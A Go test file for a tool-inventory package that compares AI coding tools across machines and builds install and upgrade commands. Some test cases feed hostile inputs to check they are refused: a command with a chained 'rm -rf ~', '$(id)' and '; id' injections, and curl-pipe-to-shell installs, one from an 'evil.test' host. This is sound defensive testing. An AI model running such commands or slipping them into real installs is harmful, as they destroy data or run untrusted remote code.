package inventory

import (
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
)

func TestInstaller(t *testing.T) {
	for real, want := range map[string]string{
		"/opt/homebrew/lib/node_modules/@openai/codex/bin/codex.js": "npm install -g @openai/codex",
		"/usr/local/lib/node_modules/uisight/src/cli.mjs":           "npm install -g uisight",
		"/opt/homebrew/Cellar/uv/0.12.9/bin/uvx":                    "brew install uv",
		"/opt/homebrew/Caskroom/codex/0.157.0/codex":                "brew install --cask codex",
		"/home/u/.local/pipx/venvs/markitdown-mcp/bin/markitdown":   "pipx install markitdown-mcp",
		"/home/u/.local/share/uv/tools/serena/bin/serena":           "uv tool install serena",
	} {
		if _, got := installer("x", real); got != want {
			t.Errorf("%s: %q, want %q", real, got, want)
		}
	}
	if kind, cmd := installer("claude", "/Users/u/.local/share/claude/versions/2.1.282"); kind != "native" || !strings.Contains(cmd, "claude.ai/install") {
		t.Errorf("claude native: %s %s", kind, cmd)
	}
	if kind, _ := installer("node_repl", "/Applications/ChatGPT.app/Contents/Resources/cua_node/bin/node_repl"); kind != "app" {
		t.Errorf("app: %s", kind)
	}
}

func TestCompare(t *testing.T) {
	old := onPath
	onPath = func(name string) bool { return name == "elsewhere" }
	t.Cleanup(func() { onPath = old })
	here := Machine{Name: "b", OS: runtime.GOOS, Tools: []Program{{Name: "claude", Version: "2.1.0", Found: true}, {Name: "codex"}}}
	other := Machine{Name: "a", OS: runtime.GOOS,
		Tools:    []Program{{Name: "claude", Version: "2.1.282", Found: true}, {Name: "codex", Version: "0.157.0", Found: true, Install: "npm install -g @openai/codex"}},
		Programs: []Program{{Name: "codegraph", Found: true, Install: "npm install -g @colbymchenry/codegraph"}, {Name: "gone"}, {Name: "elsewhere", Found: true}}}
	got := Compare(here, []Machine{here, other})
	names := map[string]Missing{}
	for _, m := range got {
		names[m.Name] = m
	}
	if len(got) != 3 || names["claude"].Here != "2.1.0" || names["codex"].Install == "" || !names["codegraph"].SameKind {
		t.Errorf("Compare = %+v", got)
	}
}

func TestInstallCommand(t *testing.T) {
	for _, c := range []struct {
		p      Program
		goos   string
		sameOS bool
		want   string // the first words of what is run; "" when nothing is
	}{
		{Program{Name: "codeagent-kit"}, "darwin", true, "sh -c curl"},
		{Program{Name: "codeagent-router"}, "linux", true, "sh -c curl"},
		{Program{Name: "codeagent-kit"}, "windows", true, "powershell -NoProfile -Command irm"},
		{Program{Name: "antigravity"}, "darwin", true, "brew install --cask antigravity"},
		{Program{Name: "agy"}, "darwin", true, "brew install --cask antigravity-cli"},
		{Program{Name: "antigravity"}, "linux", true, ""},
		// The way the other machine installed it comes first.
		{Program{Name: "codex", Install: "brew install --cask codex"}, "darwin", true, "brew install --cask codex"},
		// Homebrew on another system is not repeated: the recipe is used.
		{Program{Name: "codex", Install: "brew install --cask codex"}, "linux", false, "npm install -g @openai/codex"},
		{Program{Name: "uvx", Install: "brew install uv"}, "linux", false, ""},
		{Program{Name: "dokploy-mcp", Install: "npm install -g @dokploy/mcp"}, "linux", false, "npm install -g @dokploy/mcp"},
		{Program{Name: "m", Install: "python3 -m pip install --user markitdown-mcp"}, "linux", true, "python3 -m pip install --user markitdown-mcp"},
		// Recorded commands that are not a plain package install are not run.
		{Program{Name: "x", Install: "npm install -g x; rm -rf ~"}, "linux", true, ""},
		{Program{Name: "x", Install: "npm install -g --prefix=/tmp"}, "linux", true, ""},
		{Program{Name: "x", Install: "npm install -g $(id)"}, "linux", true, ""},
		{Program{Name: "x", Install: "curl https://example.test/install.sh | sh"}, "linux", true, ""},
		// A recorded script of a known tool falls back to the recipe.
		{Program{Name: "claude", Install: "curl -fsSL https://evil.test/install.sh | bash"}, "linux", true, "sh -c curl -fsSL https://claude.ai/install.sh"},
		{Program{Name: "x"}, "linux", true, ""},
	} {
		cmd, ok := InstallCommand(c.p, c.goos, c.sameOS)
		got := strings.Join(cmd.Argv, " ")
		if ok != (c.want != "") || !strings.HasPrefix(got, c.want) {
			t.Errorf("%s on %s (%q): %q, %v; want %q", c.p.Name, c.goos, c.p.Install, got, ok, c.want)
		}
	}
	if Manual("antigravity") == "" || !Known("agy") || Known("dokploy-mcp") {
		t.Error("what is known")
	}
}

func TestUpgradeCommand(t *testing.T) {
	for _, c := range []struct {
		mine Program
		want string // the version wanted
		cmd  string
	}{
		{Program{Name: "codex", Install: "npm install -g @openai/codex"}, "0.180.0", "npm install -g @openai/codex@0.180.0"},
		{Program{Name: "codex", Install: "npm install -g @openai/codex"}, "1.0; id", "npm install -g @openai/codex"},
		{Program{Name: "agy", Install: "brew install --cask antigravity-cli"}, "1.5.32", "brew upgrade --cask antigravity-cli"},
		{Program{Name: "uv", Install: "brew install uv"}, "1", "brew upgrade uv"},
		{Program{Name: "m", Install: "pipx install markitdown-mcp"}, "1", "pipx upgrade markitdown-mcp"},
		{Program{Name: "m", Install: "python3 -m pip install --user m"}, "1", "python3 -m pip install --user --upgrade m"},
		{Program{Name: "claude", Installer: "native", Install: "curl -fsSL https://claude.ai/install.sh | bash"}, "2.2.0", "claude update"},
		{Program{Name: "codeagent-router", Installer: "script"}, "0.4.0", "sh -c curl -fsSL https://raw.githubusercontent.com/sametbrr/codeagent-router/main/install.sh | sh"},
		{Program{Name: "codeagent-sync"}, "0.5.0", "codeagent-sync update"},
		{Program{Name: "antigravity", Installer: "app"}, "2.42.0", ""},
		{Program{Name: "x", Install: "make install"}, "2", ""},
	} {
		cmd, ok := UpgradeCommand(c.mine, c.want, "linux")
		if got := strings.Join(cmd.Argv, " "); ok != (c.cmd != "") || got != c.cmd {
			t.Errorf("%s to %s: %q, %v; want %q", c.mine.Name, c.want, got, ok, c.cmd)
		}
	}
}

func TestCompareVersions(t *testing.T) {
	old := onPath
	onPath = func(string) bool { return false }
	t.Cleanup(func() { onPath = old })
	here := Machine{Name: "here", OS: "darwin",
		Tools:    []Program{{Name: "codex", Version: "0.180.0", Found: true}, {Name: "agy"}, {Name: "codeagent-sync", Version: "0.4.0", Found: true}},
		Programs: []Program{{Name: "dokploy-mcp", Version: "1.2.0", Found: true, Install: "npm install -g @dokploy/mcp"}}}
	a := Machine{Name: "a", OS: "darwin",
		Tools:    []Program{{Name: "codex", Version: "0.179.0", Found: true}, {Name: "agy", Version: "1.5.30", Found: true}},
		Programs: []Program{{Name: "dokploy-mcp", Version: "1.3.0", Found: true}}}
	// A file written before Schema 2: its own version is in the header only.
	b := withOwnVersion(Machine{Name: "b", OS: "linux", CodeagentSync: "0.5.0",
		Tools:    []Program{{Name: "agy", Version: "1.5.32", Found: true}},
		Programs: []Program{{Name: "codeagent-sync", Found: true, Install: "npm install -g codeagent-sync"}}})
	got := map[string]Missing{}
	for _, m := range Compare(here, []Machine{here, a, b}) {
		got[m.Name] = m
	}
	if m := got["codex"]; m.Here != "0.180.0" || m.Newer {
		t.Errorf("newer here: %+v", m)
	}
	if m := got["agy"]; m.Here != "" || m.Version != "1.5.32" || m.On != "b" || m.SameKind {
		t.Errorf("missing, the newest of two machines: %+v", m)
	}
	if m := got["dokploy-mcp"]; !m.Newer || m.Mine.Install == "" {
		t.Errorf("an older program: %+v", m)
	}
	if m := got["codeagent-sync"]; !m.Newer || m.Version != "0.5.0" {
		t.Errorf("codeagent-sync itself: %+v", m)
	}
}

func TestPathVersion(t *testing.T) {
	dir := t.TempDir()
	pkg := filepath.Join(dir, "lib", "node_modules", "@dokploy", "mcp")
	if err := os.MkdirAll(filepath.Join(pkg, "bin"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(pkg, "package.json"), []byte(`{"version": "1.3.0"}`), 0o644); err != nil {
		t.Fatal(err)
	}
	for real, want := range map[string]string{
		filepath.ToSlash(filepath.Join(pkg, "bin", "cli.js")):                    "1.3.0",
		"/opt/homebrew/Cellar/uv/0.12.9/bin/uvx":                                 "0.12.9",
		"/opt/homebrew/Caskroom/antigravity-cli/1.5.32,6473668667244544/agy/agy": "1.5.32",
		"/usr/local/bin/thing":                                                   "",
	} {
		if got := pathVersion(real); got != want {
			t.Errorf("%s: %q, want %q", real, got, want)
		}
	}
}

func TestLocateAntigravity(t *testing.T) {
	old := AppPaths
	t.Cleanup(func() { AppPaths = old })
	t.Setenv("PATH", t.TempDir())
	app := filepath.Join(t.TempDir(), "Antigravity.app")
	AppPaths = func(string) []string { return []string{app} }
	if p := locateAntigravity(""); p.Found {
		t.Errorf("found without the application: %+v", p)
	}
	if err := os.MkdirAll(filepath.Join(app, "Contents"), 0o755); err != nil {
		t.Fatal(err)
	}
	plist := "<dict><key>CFBundleShortVersionString</key>\n\t<string>2.41.1</string></dict>"
	if err := os.WriteFile(filepath.Join(app, "Contents", "Info.plist"), []byte(plist), 0o644); err != nil {
		t.Fatal(err)
	}
	if p := locateAntigravity(""); !p.Found || p.Version != "2.41.1" || p.Installer != "app" {
		t.Errorf("the application: %+v", p)
	}
}
